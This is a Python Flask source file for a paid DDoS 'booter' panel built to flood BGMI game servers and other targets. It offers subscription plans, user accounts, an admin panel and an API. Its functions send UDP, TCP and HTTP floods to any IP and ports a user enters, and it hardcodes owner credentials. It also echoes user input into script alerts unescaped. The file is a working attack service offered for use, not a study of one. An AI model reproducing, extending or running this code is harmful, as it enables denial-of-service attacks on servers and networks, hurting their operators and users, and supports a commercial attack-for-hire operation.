import os
import time
import uuid
import hashlib
import threading
import socket
import random
from datetime import datetime, timedelta
from flask import Flask, request, jsonify, session, redirect, url_for, render_template
import pymongo
from bson.objectid import ObjectId

app = Flask(__name__)
app.secret_key = "primexarmy_secret_key_2024"

# --- CONFIGURATION ---
MONGO_URL = os.getenv("MONGO_URL", "")

# Owner Login
OWNER_USERNAME = "primexarmy"
OWNER_PASSWORD = "primexarmy@2024"
SITE_NAME = ""
SITE_URL = ""

# MongoDB Connection
mongo_client = None
db = None
users_col = None
attacks_col = None
mongo_connected = False

# Retry connection logic
for attempt in range(3):
    try:
        mongo_client = pymongo.MongoClient(MONGO_URL, serverSelectionTimeoutMS=5000)
        mongo_client.admin.command('ping')
        db = mongo_client['primexarmy']
        users_col = db['users']
        attacks_col = db['attacks']
        mongo_connected = True
        print("✅ MongoDB connected successfully")
        break
    except Exception as e:
        print(f"⚠️ MongoDB connection attempt {attempt + 1} failed: {e}")
        mongo_connected = False
        time.sleep(2)

# Attack Methods with BGMI
ATTACK_METHODS = ["UDP", "TCP", "HTTP", "SYN", "ICMP", "BGMI"]

# BGMI Specific Ports
BGMI_PORTS = [9001, 9002, 9003, 9004, 9005, 10001, 10002, 10003, 10004, 10005]

# Plans
PLANS = {
    "free": {"name": "FREE", "daily_limit": 5, "max_duration": 60, "color": "secondary", "price": 0},
    "basic": {"name": "BASIC", "daily_limit": 20, "max_duration": 180, "color": "primary", "price": 10},
    "premium": {"name": "PREMIUM", "daily_limit": 100, "max_duration": 600, "color": "warning", "price": 25},
    "vip": {"name": "VIP", "daily_limit": 500, "max_duration": 3600, "color": "danger", "price": 50}
}

# ============ BGMI ATTACK FUNCTION ============

def bgmi_attack(target_ip, port, duration, attack_id, username):
    """BGMI Specific Attack - UDP Flood on BGMI ports"""
    try:
        # BGMI ke specific ports
        if port and port != 0 and port != "0":
            ports_to_attack = [int(port)]
        else:
            ports_to_attack = BGMI_PORTS
        
        # Create UDP socket
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.settimeout(1)
        
        # BGMI game packets (realistic traffic)
        bgmi_payloads = [
            b'\x01' + random._urandom(50),   # Position update
            b'\x02' + random._urandom(100),  # Player movement
            b'\x03' + random._urandom(75),   # Weapon fire
            b'\x04' + random._urandom(200),  # Vehicle movement
            b'\x05' + random._urandom(150),  # Player action
            random._urandom(512),            # Random large packet
            random._urandom(1024),           # Max UDP packet
            b'\xff' * 512,                   # Flood packet
            b'\x00' * 1024,                  # Null packet
            b'\x01' * 800,                   # Fill packet
            b'\x02' * 600                    # Data packet
        ]
        
        end_time = time.time() + duration
        packets_sent = 0
        
        print(f"🎯 BGMI Attack Started: {target_ip}")
        print(f"📡 Ports: {ports_to_attack}")
        print(f"⏱️ Duration: {duration} seconds")
        print(f"👤 User: {username}")
        
        # Update attack status to running
        if attacks_col:
            attacks_col.update_one({"_id": attack_id}, {"$set": {"status": "running", "started_at": time.time()}})
        
        while time.time() < end_time:
            for bgmi_port in ports_to_attack:
                # Send multiple packets per port per cycle
                for _ in range(50):
                    payload = random.choice(bgmi_payloads)
                    try:
                        sock.sendto(payload, (target_ip, bgmi_port))
                        packets_sent += 1
                    except:
                        pass
            time.sleep(0.0005)  # Small delay to prevent blocking
        
        sock.close()
        
        # Update attack record as completed
        if attacks_col:
            attacks_col.update_one(
                {"_id": attack_id},
                {"$set": {
                    "status": "completed", 
                    "packets_sent": packets_sent,
                    "completed_at": time.time()
                }}
            )
        
        print(f"✅ BGMI Attack Completed: {packets_sent} packets sent to {target_ip}")
        return packets_sent
        
    except Exception as e:
        print(f"❌ BGMI Attack Error: {e}")
        if attacks_col:
            attacks_col.update_one({"_id": attack_id}, {"$set": {"status": "failed", "error": str(e)}})
        return 0

# ============ UDP ATTACK FUNCTION ============

def udp_attack(target_ip, port, duration, attack_id, username):
    """Generic UDP Flood Attack"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        
        payload = random._urandom(65500)
        end_time = time.time() + duration
        packets_sent = 0
        
        print(f"🎯 UDP Attack Started: {target_ip}:{port}")
        
        if attacks_col:
            attacks_col.update_one({"_id": attack_id}, {"$set": {"status": "running", "started_at": time.time()}})
        
        while time.time() < end_time:
            for _ in range(100):
                try:
                    sock.sendto(payload, (target_ip, port))
                    packets_sent += 1
                except:
                    pass
            time.sleep(0.001)
        
        sock.close()
        
        if attacks_col:
            attacks_col.update_one({"_id": attack_id}, {"$set": {"status": "completed", "packets_sent": packets_sent}})
        
        print(f"✅ UDP Attack Completed: {packets_sent} packets sent")
        return packets_sent
    except Exception as e:
        print(f"❌ UDP Attack Error: {e}")
        if attacks_col:
            attacks_col.update_one({"_id": attack_id}, {"$set": {"status": "failed", "error": str(e)}})
        return 0

# ============ TCP ATTACK FUNCTION ============

def tcp_attack(target_ip, port, duration, attack_id, username):
    """TCP Flood Attack"""
    try:
        end_time = time.time() + duration
        packets_sent = 0
        
        print(f"🎯 TCP Attack Started: {target_ip}:{port}")
        
        if attacks_col:
            attacks_col.update_one({"_id": attack_id}, {"$set": {"status": "running", "started_at": time.time()}})
        
        def tcp_sender():
            nonlocal packets_sent
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.5)
                sock.connect((target_ip, port))
                while time.time() < end_time:
                    try:
                        sock.send(b"GET / HTTP/1.1\r\nHost: " + target_ip.encode() + b"\r\n\r\n" * 100)
                        packets_sent += 100
                    except:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.connect((target_ip, port))
            except:
                pass
        
        threads = []
        for _ in range(50):
            t = threading.Thread(target=tcp_sender)
            t.daemon = True
            t.start()
            threads.append(t)
        
        time.sleep(duration)
        
        if attacks_col:
            attacks_col.update_one({"_id": attack_id}, {"$set": {"status": "completed", "packets_sent": packets_sent}})
        
        print(f"✅ TCP Attack Completed: {packets_sent} packets sent")
        return packets_sent
    except Exception as e:
        print(f"❌ TCP Attack Error: {e}")
        if attacks_col:
            attacks_col.update_one({"_id": attack_id}, {"$set": {"status": "failed", "error": str(e)}})
        return 0

# ============ HTTP ATTACK FUNCTION ============

def http_attack(target_ip, port, duration, attack_id, username):
    """HTTP Flood Attack"""
    try:
        import requests
        from concurrent.futures import ThreadPoolExecutor
        
        if not target_ip.startswith('http'):
            target_ip = f"http://{target_ip}"
        if port != 80 and port != 443:
            target_ip = f"{target_ip}:{port}"
        
        user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X)',
            'Mozilla/5.0 (Linux; Android 11) AppleWebKit/537.36'
        ]
        
        end_time = time.time() + duration
        packets_sent = 0
        
        print(f"🎯 HTTP Attack Started: {target_ip}")
        
        if attacks_col:
            attacks_col.update_one({"_id": attack_id}, {"$set": {"status": "running", "started_at": time.time()}})
        
        def http_sender():
            nonlocal packets_sent
            session = requests.Session()
            while time.time() < end_time:
                try:
                    headers = {'User-Agent': random.choice(user_agents)}
                    session.get(target_ip + f"?_{random.randint(1,999999)}", headers=headers, timeout=2)
                    packets_sent += 1
                except:
                    pass
        
        with ThreadPoolExecutor(max_workers=100) as executor:
            futures = [executor.submit(http_sender) for _ in range(50)]
        
        if attacks_col:
            attacks_col.update_one({"_id": attack_id}, {"$set": {"status": "completed", "packets_sent": packets_sent}})
        
        print(f"✅ HTTP Attack Completed: {packets_sent} requests sent")
        return packets_sent
    except Exception as e:
        print(f"❌ HTTP Attack Error: {e}")
        if attacks_col:
            attacks_col.update_one({"_id": attack_id}, {"$set": {"status": "failed", "error": str(e)}})
        return 0

# ============ HELPER FUNCTIONS ============

def hash_password(password):
    return hashlib.sha256(password.encode()).hexdigest()

def get_user():
    if 'user_id' in session:
        if session.get('is_owner'):
            return {"username": OWNER_USERNAME, "is_owner": True, "plan": "vip", "_id": "owner", "api_key": "owner_api_key_123"}
        if mongo_connected and users_col is not None:
            try:
                user = users_col.find_one({"_id": ObjectId(session['user_id'])})
                return user
            except:
                return None
    return None

def launch_attack_thread(target, port, method, duration, attack_id, username):
    """Main attack launcher"""
    if method == "BGMI":
        bgmi_attack(target, port, duration, attack_id, username)
    elif method == "UDP":
        udp_attack(target, port, duration, attack_id, username)
    elif method == "TCP":
        tcp_attack(target, port, duration, attack_id, username)
    elif method == "HTTP":
        http_attack(target, port, duration, attack_id, username)
    else:
        udp_attack(target, port, duration, attack_id, username)

# ============ WEB ROUTES ============

@app.route('/')
def index():
    user = get_user()
    return render_template('index.html', user=user, site_name=SITE_NAME)

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')
        
        # Owner login
        if username == OWNER_USERNAME and password == OWNER_PASSWORD:
            session.clear()
            session['user_id'] = "owner"
            session['username'] = OWNER_USERNAME
            session['is_owner'] = True
            return '<script>alert("Welcome Owner!"); window.location.href="/dashboard";</script>'
        
        # User login
        if mongo_connected and users_col is not None:
            try:
                user = users_col.find_one({"username": username})
                if user and user.get('password') == hash_password(password):
                    session.clear()
                    session['user_id'] = str(user['_id'])
                    session['username'] = user['username']
                    session['is_owner'] = False
                    return '<script>alert("Login successful!"); window.location.href="/dashboard";</script>'
            except Exception as e:
                print(f"Login error: {e}")
        
        return '<script>alert("Invalid credentials!"); window.location.href="/login";</script>'
    
    return render_template('login.html', site_name=SITE_NAME)

@app.route('/register', methods=['GET', 'POST'])
def register():
    if request.method == 'POST':
        username = request.form.get('username')
        email = request.form.get('email')
        password = request.form.get('password')
        confirm = request.form.get('confirm_password')
        
        if not username or not email or not password:
            return '<script>alert("All fields required!"); window.location.href="/register";</script>'
        
        if username == OWNER_USERNAME:
            return '<script>alert("Username not available!"); window.location.href="/register";</script>'
        
        if password != confirm:
            return '<script>alert("Passwords do not match!"); window.location.href="/register";</script>'
        
        if len(password) < 6:
            return '<script>alert("Password must be 6+ characters!"); window.location.href="/register";</script>'
        
        if not mongo_connected or users_col is None:
            return '<script>alert("Database error! Please try again."); window.location.href="/register";</script>'
        
        try:
            if users_col.find_one({"username": username}):
                return '<script>alert("Username already exists!"); window.location.href="/register";</script>'
            
            api_key = hashlib.sha256(f"{username}{time.time()}".encode()).hexdigest()
            
            user_data = {
                "username": username,
                "email": email,
                "password": hash_password(password),
                "plan": "free",
                "expiry": time.time() + (7 * 86400),
                "created_at": time.time(),
                "total_attacks": 0,
                "api_key": api_key
            }
            
            result = users_col.insert_one(user_data)
            
            session.clear()
            session['user_id'] = str(result.inserted_id)
            session['username'] = username
            session['is_owner'] = False
            
            return '<script>alert("Registration successful! 7 days free trial."); window.location.href="/dashboard";</script>'
            
        except Exception as e:
            print(f"Registration error: {e}")
            return '<script>alert("Registration failed! Please try again."); window.location.href="/register";</script>'
    
    return render_template('register.html', site_name=SITE_NAME)

@app.route('/dashboard')
def dashboard():
    user = get_user()
    if not user:
        return redirect('/login')
    
    is_owner = user.get('is_owner', False)
    plan_name = user.get('plan', 'vip' if is_owner else 'free')
    plan = PLANS.get(plan_name, PLANS['free'])
    
    today = datetime.now().strftime('%Y-%m-%d')
    
    # Get stats
    if mongo_connected and attacks_col is not None:
        if is_owner:
            today_attacks = attacks_col.count_documents({"date": today})
            total_attacks = attacks_col.count_documents({})
            pending_attacks = attacks_col.count_documents({"status": "pending"})
        else:
            today_attacks = attacks_col.count_documents({"user_id": user['_id'], "date": today})
            total_attacks = attacks_col.count_documents({"user_id": user['_id']})
            pending_attacks = attacks_col.count_documents({"user_id": user['_id'], "status": "pending"})
    else:
        today_attacks = total_attacks = pending_attacks = 0
    
    days_left = 365 if is_owner else max(0, int((user.get('expiry', 0) - time.time())/86400))
    
    return render_template('dashboard.html',
        user=user,
        plan=plan,
        today_attacks=today_attacks,
        total_attacks=total_attacks,
        pending_attacks=pending_attacks,
        days_left=days_left,
        attack_methods=ATTACK_METHODS,
        site_name=SITE_NAME
    )

@app.route('/attack', methods=['GET', 'POST'])
def attack():
    user = get_user()
    if not user:
        return redirect('/login')
    
    is_owner = user.get('is_owner', False)
    plan_name = user.get('plan', 'vip' if is_owner else 'free')
    plan = PLANS.get(plan_name, PLANS['free'])
    
    today = datetime.now().strftime('%Y-%m-%d')
    
    if mongo_connected and attacks_col is not None:
        if is_owner:
            today_attacks = attacks_col.count_documents({"date": today})
        else:
            today_attacks = attacks_col.count_documents({"user_id": user['_id'], "date": today})
    else:
        today_attacks = 0
    
    if request.method == 'POST':
        target = request.form.get('target')
        port = request.form.get('port')
        method = request.form.get('method')
        duration = request.form.get('duration')
        
        if not target or not port or not method or not duration:
            return '<script>alert("All fields required!"); window.location.href="/attack";</script>'
        
        try:
            duration = int(duration)
            if duration < 10:
                return '<script>alert("Minimum 10 seconds!"); window.location.href="/attack";</script>'
            if not is_owner and duration > plan['max_duration']:
                return f'<script>alert("Max {plan["max_duration"]} seconds for your plan!"); window.location.href="/attack";</script>'
        except:
            return '<script>alert("Invalid duration!"); window.location.href="/attack";</script>'
        
        try:
            port = int(port)
            if port < 0 or port > 65535:
                return '<script>alert("Invalid port (0-65535)! Port 0 = all BGMI ports"); window.location.href="/attack";</script>'
        except:
            return '<script>alert("Invalid port!"); window.location.href="/attack";</script>'
        
        if mongo_connected and attacks_col is not None:
            attack_data = {
                "user_id": user['_id'] if not is_owner else "owner",
                "username": user['username'],
                "target": target,
                "port": port,
                "method": method,
                "duration": duration,
                "status": "pending",
                "date": datetime.now().strftime('%Y-%m-%d'),
                "created_at": time.time()
            }
            result = attacks_col.insert_one(attack_data)
            attack_id = result.inserted_id
            
            # Update user attack count
            if users_col and not is_owner:
                users_col.update_one({"_id": user['_id']}, {"$inc": {"total_attacks": 1}})
            
            # Launch attack in background
            thread = threading.Thread(
                target=launch_attack_thread,
                args=(target, port, method, duration, attack_id, user['username'])
            )
            thread.daemon = True
            thread.start()
        
        if method == "BGMI":
            return '<script>alert("🔥 BGMI ATTACK LAUNCHED! 🔥\\nTarget: ' + target + '\\nDuration: ' + str(duration) + ' seconds\\nPorts: All BGMI ports (9001-9005, 10001-10005)"); window.location.href="/history";</script>'
        else:
            return '<script>alert("Attack launched!\\nTarget: ' + target + '\\nMethod: ' + method + '\\nDuration: ' + str(duration) + 's"); window.location.href="/history";</script>'
    
    return render_template('attack.html',
        user=user,
        plan=plan,
        today_attacks=today_attacks,
        attack_methods=ATTACK_METHODS,
        site_name=SITE_NAME
    )

@app.route('/history')
def history():
    user = get_user()
    if not user:
        return redirect('/login')
    
    is_owner = user.get('is_owner', False)
    
    attacks = []
    if mongo_connected and attacks_col is not None:
        if is_owner:
            attacks = list(attacks_col.find().sort("created_at", -1).limit(100))
        else:
            attacks = list(attacks_col.find({"user_id": user['_id']}).sort("created_at", -1).limit(100))
    
    return render_template('history.html', attacks=attacks, site_name=SITE_NAME)

@app.route('/pricing')
def pricing():
    user = get_user()
    return render_template('pricing.html', plans=PLANS, user=user, site_name=SITE_NAME)

@app.route('/api')
def api_page():
    user = get_user()
    if not user:
        return redirect('/login')
    return render_template('api.html', user=user, site_name=SITE_NAME, site_url=SITE_URL)

@app.route('/admin')
def admin_dashboard():
    user = get_user()
    if not user or not user.get('is_owner'):
        return '<script>alert("Access Denied!"); window.location.href="/dashboard";</script>'
    
    all_users = []
    if mongo_connected and users_col is not None:
        all_users = list(users_col.find().sort("created_at", -1))
    
    total_attacks = attacks_col.count_documents({}) if attacks_col else 0
    today = datetime.now().strftime('%Y-%m-%d')
    today_attacks = attacks_col.count_documents({"date": today}) if attacks_col else 0
    pending_attacks = attacks_col.count_documents({"status": "pending"}) if attacks_col else 0
    
    recent_users = all_users[:5]
    
    recent_attacks = []
    if attacks_col:
        recent_attacks = list(attacks_col.find().sort("created_at", -1).limit(5))
    
    return render_template('admin.html',
        total_users=len(all_users),
        total_attacks=total_attacks,
        today_attacks=today_attacks,
        pending_attacks=pending_attacks,
        recent_users=recent_users,
        recent_attacks=recent_attacks,
        site_name=SITE_NAME
    )

@app.route('/admin/users')
def admin_users():
    user = get_user()
    if not user or not user.get('is_owner'):
        return redirect('/dashboard')
    
    all_users = []
    if mongo_connected and users_col is not None:
        all_users = list(users_col.find().sort("created_at", -1))
    
    return render_template('admin_users.html', users=all_users, plans=PLANS, site_name=SITE_NAME)

@app.route('/admin/user/create', methods=['POST'])
def admin_create_user():
    user = get_user()
    if not user or not user.get('is_owner'):
        return jsonify({"success": False, "error": "Unauthorized"}), 403
    
    data = request.get_json()
    username = data.get('username')
    email = data.get('email')
    password = data.get('password')
    plan = data.get('plan', 'free')
    days = int(data.get('days', 30))
    
    if not username or not email or not password:
        return jsonify({"success": False, "error": "Missing fields"})
    
    if users_col.find_one({"username": username}):
        return jsonify({"success": False, "error": "Username exists"})
    
    api_key = hashlib.sha256(f"{username}{time.time()}".encode()).hexdigest()
    
    user_data = {
        "username": username,
        "email": email,
        "password": hash_password(password),
        "plan": plan,
        "expiry": time.time() + (days * 86400),
        "created_at": time.time(),
        "total_attacks": 0,
        "api_key": api_key
    }
    
    users_col.insert_one(user_data)
    return jsonify({"success": True})

@app.route('/admin/user/delete/<user_id>', methods=['DELETE'])
def admin_delete_user(user_id):
    user = get_user()
    if not user or not user.get('is_owner'):
        return jsonify({"success": False, "error": "Unauthorized"}), 403
    
    users_col.delete_one({"_id": ObjectId(user_id)})
    return jsonify({"success": True})

@app.route('/admin/upgrade-user', methods=['POST'])
def admin_upgrade_user():
    user = get_user()
    if not user or not user.get('is_owner'):
        return jsonify({"success": False, "error": "Unauthorized"}), 403
    
    data = request.get_json()
    user_id = data.get('user_id')
    plan = data.get('plan')
    
    if not user_id or not plan:
        return jsonify({"success": False, "error": "Missing fields"})
    
    if mongo_connected and users_col is not None:
        new_expiry = time.time() + (30 * 86400)
        users_col.update_one(
            {"_id": ObjectId(user_id)},
            {"$set": {"plan": plan, "expiry": new_expiry}}
        )
        return jsonify({"success": True})
    
    return jsonify({"success": False, "error": "Database error"})

# ============ API ROUTES ============

@app.route('/api/v1/stats', methods=['GET'])
def api_stats():
    api_key = request.headers.get('X-API-Key')
    if not api_key:
        return jsonify({"error": "API key required"}), 401
    
    user = users_col.find_one({"api_key": api_key})
    if not user:
        return jsonify({"error": "Invalid API key"}), 401
    
    today = datetime.now().strftime('%Y-%m-%d')
    today_attacks = attacks_col.count_documents({"user_id": str(user['_id']), "date": today}) if attacks_col else 0
    total_attacks = attacks_col.count_documents({"user_id": str(user['_id'])}) if attacks_col else 0
    days_left = max(0, int((user.get('expiry', 0) - time.time())/86400))
    
    return jsonify({
        "username": user['username'],
        "plan": user.get('plan', 'free'),
        "expiry": user.get('expiry', 0),
        "days_left": days_left,
        "today_attacks": today_attacks,
        "total_attacks": total_attacks,
        "api_key": user.get('api_key')
    })

@app.route('/api/v1/attack', methods=['POST'])
def api_attack():
    api_key = request.headers.get('X-API-Key')
    if not api_key:
        return jsonify({"error": "API key required"}), 401
    
    user = users_col.find_one({"api_key": api_key})
    if not user:
        return jsonify({"error": "Invalid API key"}), 401
    
    data = request.get_json()
    target = data.get('target')
    port = data.get('port', 0)
    method = data.get('method', 'UDP')
    duration = data.get('duration', 60)
    
    if not target:
        return jsonify({"error": "Target required"}), 400
    
    plan_name = user.get('plan', 'free')
    plan = PLANS.get(plan_name, PLANS['free'])
    
    today = datetime.now().strftime('%Y-%m-%d')
    today_attacks = attacks_col.count_documents({"user_id": str(user['_id']), "date": today}) if attacks_col else 0
    
    if today_attacks >= plan['daily_limit']:
        return jsonify({"error": "Daily limit reached"}), 429
    
    if duration > plan['max_duration']:
        return jsonify({"error": f"Max duration {plan['max_duration']}s"}), 400
    
    attack_data = {
        "user_id": str(user['_id']),
        "username": user['username'],
        "target": target,
        "port": port,
        "method": method,
        "duration": duration,
        "status": "pending",
        "date": today,
        "created_at": time.time()
    }
    
    result = attacks_col.insert_one(attack_data)
    
    # Launch attack in background
    thread = threading.Thread(
        target=launch_attack_thread,
        args=(target, port, method, duration, result.inserted_id, user['username'])
    )
    thread.daemon = True
    thread.start()
    
    return jsonify({
        "success": True,
        "message": f"Attack queued: {target}:{port} for {duration}s",
        "attack_id": str(result.inserted_id)
    })

@app.route('/logout')
def logout():
    session.clear()
    return '<script>alert("Logged out!"); window.location.href="/";</script>'

@app.route('/health')
def health():
    return jsonify({"status": "healthy", "mongo_connected": mongo_connected})

if __name__ == "__main__":
    port = int(os.getenv("PORT", 8080))
    
    print("=" * 60)
    print(f"🔥 {SITE_NAME} BGMI ATTACK PANEL STARTING 🔥")
    print("=" * 60)
    print(f"👤 Owner: {OWNER_USERNAME}")
    print(f"🔑 Password: {OWNER_PASSWORD}")
    print(f"🌐 URL: {SITE_URL}")
    print(f"📊 MongoDB Status: {'Connected ✅' if mongo_connected else 'Disconnected ❌'}")
    print("=" * 60)
    print("🎮 BGMI Attack Mode: ACTIVE")
    print(f"📡 BGMI Ports: {BGMI_PORTS}")
    print("=" * 60)
    
    app.run(host='0.0.0.0', port=port, debug=False, threaded=True)
